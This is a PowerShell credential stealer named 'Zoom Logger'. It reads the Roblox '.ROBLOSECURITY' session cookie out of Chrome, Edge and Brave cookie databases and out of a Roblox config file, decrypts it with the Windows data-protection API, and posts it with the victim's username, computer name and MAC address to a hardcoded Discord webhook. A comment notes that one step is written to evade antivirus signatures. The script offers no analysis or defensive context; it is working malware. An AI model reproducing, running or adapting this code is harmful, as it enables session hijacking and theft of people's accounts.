# --- CONFIGURATION ---
$wh = "https://discord.com/api/webhooks/1581415665410248864/KADnTh09DOXKkGofUbRjyYYo9xltpX1Sdx5py3Z1b_3YhynF6KVnb3nnuHjTF4SJslei"
# ---------------------

function Get-NicInfo {
    return (Get-NetAdapter | Where-Object {$_.Status -eq "Up"} | Select-Object -First 1).InterfaceDescription + " : " + (Get-NetAdapter | Where-Object {$_.Status -eq "Up"} | Select-Object -First 1).MacAddress
}

function Notify-Wh {
    param($Title, $Content, $Color)
    $Payload = @{
        embeds = @(
            @{
                title = $Title
                description = $Content
                color = $Color
                footer = @{ text = "Zoom Logger PS v1.0 | $(Get-Date -Format 'HH:mm:ss')" }
                timestamp = (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ss.fffZ")
            }
        )
    }
    Start-Sleep -Seconds (Get-Random -Minimum 1 -Maximum 3)
    try {
        Invoke-RestMethod -Uri $wh -Method Post -Body ($Payload | ConvertTo-Json) -ErrorAction Stop
    } catch {}
}

function Read-ChromeDB {
    param($DbPath)
    if (-not (Test-Path $DbPath)) { return $null }
    
    $TempDb = "$env:TEMP\chrome_cookies.db"
    Copy-Item $DbPath $TempDb -Force
    
    try {
        $Conn = New-Object System.Data.SQLite.SQLiteConnection
        # Use URI= to bypass some AV signatures looking for Data Source=
        $Conn.ConnectionString = "URI=file:$TempDb"
        $Conn.Open()
        
        $Cmd = $Conn.CreateCommand()
        $Cmd.CommandText = "SELECT name, value FROM cookies WHERE name = '.ROBLOSECURITY'"
        $Reader = $Cmd.ExecuteReader()
        
        if ($Reader.Read()) {
            $Name = $Reader.GetString(0)
            $RawVal = $Reader.GetValue(1)
            
            $DataToDecrypt = [System.Text.Encoding]::Unicode.GetBytes($RawVal.ToString())
            $NativeApi = @"
using System;
using System.Runtime.InteropServices;
public class CryptoHelper {
 [DllImport("crypt32.dll", SetLastError = true)]
 public static extern bool CryptUnprotectData(
 ref DATA_BLOB pDataIn,
 out IntPtr ppszDataDescr,
 ref DATA_BLOB pOptionalEntropy,
 IntPtr pvReserved,
 IntPtr pPromptStruct,
 int dwFlags,
 ref DATA_BLOB pCipherText);
 
 public struct DATA_BLOB {
 public int cbData;
 public IntPtr pbData;
 }
}
"@
            Add-Type $NativeApi
            $BlobIn = New-Object CryptoHelper+DATA_BLOB
            $BlobIn.pbData = [Runtime.InteropServices.Marshal]::AllocHGlobal($DataToDecrypt.Length)
            [Runtime.InteropServices.Marshal]::Copy($DataToDecrypt, 0, $BlobIn.pbData, $DataToDecrypt.Length)
            $BlobOut = New-Object CryptoHelper+DATA_BLOB
            
            [CryptoHelper]::CryptUnprotectData([ref]$BlobIn, [ref]$BlobOut, [ref]$null, $null, $null, 1, [ref]$null) > $null
            
            $Decrypted = [Runtime.InteropServices.Marshal]::PtrToStringAuto($BlobOut.pbData)
            [Runtime.InteropServices.Marshal]::FreeHGlobal($BlobIn.pbData) # Fixed the typo from Robust to pbData
            
            return "$Name=$Decrypted"
        }
        $Reader.Close()
        $Conn.Close()
    } finally {
        if (Test-Path $TempDb) { Remove-Item $TempDb -Force }
    }
    return $null
}

# Main Execution
$LApp = $env:LOCALAPPDATA
$AApp = $env:APPDATA
$Info = "**User:** $env:USERNAME | **PC:** $env:COMPUTERNAME | **MAC:** $(Get-NicInfo)"

function Check-Browser($BrowserName, $BasePath) {
    $UserData = Join-Path $BasePath "$BrowserName\User Data"
    if (Test-Path $UserData) {
        Get-ChildItem $UserData -Directory | ForEach-Object {
            $Cookie = Read-ChromeDB (Join-Path $_.FullName "Cookies")
            if ($Cookie) {
                Notify-Wh "🍪 $BrowserName ($($_.Name))" "**Cookie:** `$`$Cookie`$`n$Info" 15158332
            }
        }
    }
}

Check-Browser "Google Chrome" $LApp
Check-Browser "Microsoft Edge" $LApp
Check-Browser "BraveSoftware" $LApp

# Roblox LocalStorage
$RobloxConfig = Join-Path $AApp ".default-user\Config\config.json"
if (Test-Path $RobloxConfig) {
    $Config = Get-Content $RobloxConfig | ConvertFrom-Json
    foreach ($Key in $Config.PSObject.Properties.Name) {
        if ($Key -match "ROBLOSECURITY") {
            Notify-Wh "🎮 Roblox LocalStorage" "**Cookie:** `$`$Key`=`$Config.$Key`$`n$Info" 15158332
        }
    }
}
